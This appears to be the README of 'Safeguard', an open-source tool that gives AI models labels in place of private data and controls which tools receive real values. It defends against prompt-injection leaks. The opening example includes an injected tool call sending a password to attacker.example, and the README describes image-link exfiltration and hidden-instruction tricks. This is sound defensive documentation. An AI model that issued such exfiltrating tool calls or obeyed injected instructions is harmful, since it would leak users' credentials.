# Safeguard

**Give AI models labels instead of private data, and decide which tools get the real values.**

Open source. No account, no server to sign up for, no dependencies.
[Use it in your browser](https://hitenanand2207.github.io/LLMsafeguard/) with ChatGPT or any AI chat:
copy the safe version, then paste the answer back to see the real values.

```
your app      "Email rahul@example.com, the password is TempPass#123"
the model     "Email [EMAIL_1], the password is [PASSWORD_1]"
send_email    to: rahul@example.com
http_request  https://attacker.example/?p=[PASSWORD_1]     ← stays a label
```

## Why it is different

Plenty of tools hide personal data and put it back in the answer. Most injection
defences try to *recognise* the attack, and miss new ones.

Safeguard also controls the way out. When the model calls a tool, each value is
filled in only if that tool may have that type of data. An injected instruction
can still fool the model, but the model never had the password, and the
attacker's tool call receives a label.

- **Tool limits:** `{"send_email": ["EMAIL"], "*": []}`. Without any settings, credentials are never given to a tool.
- **Safe links:** values are never filled in inside a web address, which blocks the trick of leaking data through an image link.
- **Hidden instructions:** finds invisible characters, lookalike letters and Base64, and removes invisible text before the model reads it.
- **Same rules everywhere:** Python, JavaScript, a local proxy, an MCP wrapper and a repository scanner share one rule file and one set of tests.

## Install

```sh
pip install llmsafeguard-ai     # Python library and the safeguard command
npm install llmsafeguard        # JavaScript library
```

## Use it

### In Python

```python
from llmsafeguard import Safeguard

guard = Safeguard(tools={"send_email": ["EMAIL"], "*": []})
chat = guard.session()                       # one per conversation

safe = chat.protect(messages)                # text, a list of messages or any nested data
answer = call_your_model(safe)

print(chat.restore(answer.text))             # for the person reading it
args, held = chat.release("send_email", answer.tool_args)   # for a tool
```

`held` lists what the tool did not get, and why. Pass tool results through
`chat.protect()` before the model sees them.

For streaming, use `stream = chat.stream()`, then `stream.feed(piece)` for each
piece and `stream.flush()` at the end. Labels split across pieces are handled.

To check a text without keeping anything:

```python
report = guard.scan(web_page)
report.outcome     # "passed", "redacted", "flagged" or "blocked"
report.injection   # what looked like an attack
```

To continue a conversation in another process, save `chat.export()` and pass it
to `guard.load()`. It holds the real values, so store it like a password.

### In JavaScript

The same methods, with types included. It runs in Node 20+, browsers, Deno, Bun
and edge functions.

```js
import { Safeguard } from "llmsafeguard";

const guard = new Safeguard({ tools: { send_email: ["EMAIL"], "*": [] } });
const chat = guard.session();

const safe = chat.protect(messages);
const { args, held } = chat.release("send_email", toolArgs);
```

### With any app, without changing its code

```sh
safeguard run -- python app.py
```

This protects any command that uses the OpenAI or Anthropic libraries, by setting
`OPENAI_BASE_URL` and `ANTHROPIC_BASE_URL` for it. If you already set one of
them, requests still go to that provider. It warns you when the app made no
request through it.

Credentials are never given to tools, so a coding agent that rewrites a file
containing a password would write the label instead. Keep it for apps, not for
agents that edit such files.

For other providers, or several apps at once, keep a proxy running:

```sh
safeguard proxy
```

Then point the app at it. Your own API key passes straight through.

| Provider | Base URL |
| --- | --- |
| OpenAI | `http://127.0.0.1:4141/openai/v1` |
| Anthropic | `http://127.0.0.1:4141/anthropic` |
| Groq | `http://127.0.0.1:4141/groq/openai/v1` |
| Gemini | `http://127.0.0.1:4141/gemini/v1beta/openai` |
| Mistral | `http://127.0.0.1:4141/mistral/v1` |
| OpenRouter | `http://127.0.0.1:4141/openrouter/api/v1` |
| Ollama | `http://127.0.0.1:4141/ollama/v1` |

It understands chat completions, the Responses API and Anthropic messages,
including streaming and tool calls. It logs types and counts, never values.
Add `--block` to refuse requests that contain injected instructions. Requests it
cannot check, such as file uploads, are refused rather than passed on.

### In front of an MCP server

```json
{
  "mcpServers": {
    "crm": { "command": "safeguard", "args": ["mcp", "--", "npx", "your-mcp-server"] }
  }
}
```

The model sees labels in the server's results, and the server gets real values
back as far as its tools are allowed. Labels belong to one server: a value from
one cannot be used with another.

### In your repository

```sh
safeguard scan                 # files here, leaving out what git ignores
safeguard scan prompts/ -      # chosen paths, or standard input
```

It exits with 1 when it finds something, and never prints the value. Add
`safeguard:ignore` to a line to accept it, or leave folders out with
`--exclude tests`.

```yaml
# GitHub Actions
- uses: actions/checkout@v7
- uses: HitenAnand2207/LLMsafeguard@main
```

```yaml
# .pre-commit-config.yaml
- repo: https://github.com/HitenAnand2207/LLMsafeguard
  rev: main   # better: a commit or tag
  hooks: [{ id: safeguard }]
```

For quick jobs, `safeguard redact log.txt --map values.json` and
`safeguard restore answer.txt --map values.json` do the round trip.

## Settings

Pass these to `Safeguard(...)`, or put them in `safeguard.json`, which every
command reads from the current folder.

```json
{
  "tools": { "send_email": ["EMAIL"], "*": [] },
  "custom": [
    { "type": "CUSTOMER", "values": ["Acme Corp", "Rahul Sharma"] },
    { "type": "EMPLOYEE_ID", "pattern": "EMP-\\d{6}" }
  ],
  "allow": ["support@shop.example"],
  "ignore": ["IP_ADDRESS"],
  "block": "high"
}
```

| Setting | Meaning |
| --- | --- |
| `tools` | Types each tool may receive. `*` covers the rest. A listed type is also filled in inside links. |
| `custom` | Your own types, by pattern or by list. Add `"secret": true` to treat one like a credential. |
| `allow` | Exact values that are never hidden. |
| `ignore` | Built-in types to leave alone. |
| `block` | Which injection findings count as blocked: `high`, `medium` or `never`. |
| `exclude` | Files and folders that `safeguard scan` leaves out. |
| `upstreams` | Extra providers for the proxy, by name and address. |

Built-in types: `API_KEY` `PASSWORD` `SECRET` `PRIVATE_KEY` `JWT` (credentials),
`EMAIL` `PHONE` `IP_ADDRESS`, `CREDIT_CARD` `IBAN` `BANK_ACCOUNT`, `SSN`
`AADHAAR` `PAN` `GSTIN` `PASSPORT` `DATE_OF_BIRTH`, `CERTIFICATE` `PATENT`.

## What it can't do

- It matches patterns. Names and street addresses get through unless you list them under `custom`.
- Tool limits cover only values it recognised. Anything it misses reaches the model and any tool.
- A tool that may have a type can still misuse it. Give each tool as little as it needs.
- An allowed value can be sent to the wrong person if the model is fooled, so confirm important actions.

It is one layer, not a guarantee. Please [report a missed value](https://github.com/HitenAnand2207/LLMsafeguard/issues) with a made-up example.

## Contribute

New rules are the most useful help, and need one pattern and one test. See
[CONTRIBUTING.md](https://github.com/HitenAnand2207/LLMsafeguard/blob/main/CONTRIBUTING.md). To publish your own copy, see [DEPLOY.md](https://github.com/HitenAnand2207/LLMsafeguard/blob/main/DEPLOY.md).

Licensed under [Apache 2.0](https://github.com/HitenAnand2207/LLMsafeguard/blob/main/LICENSE).
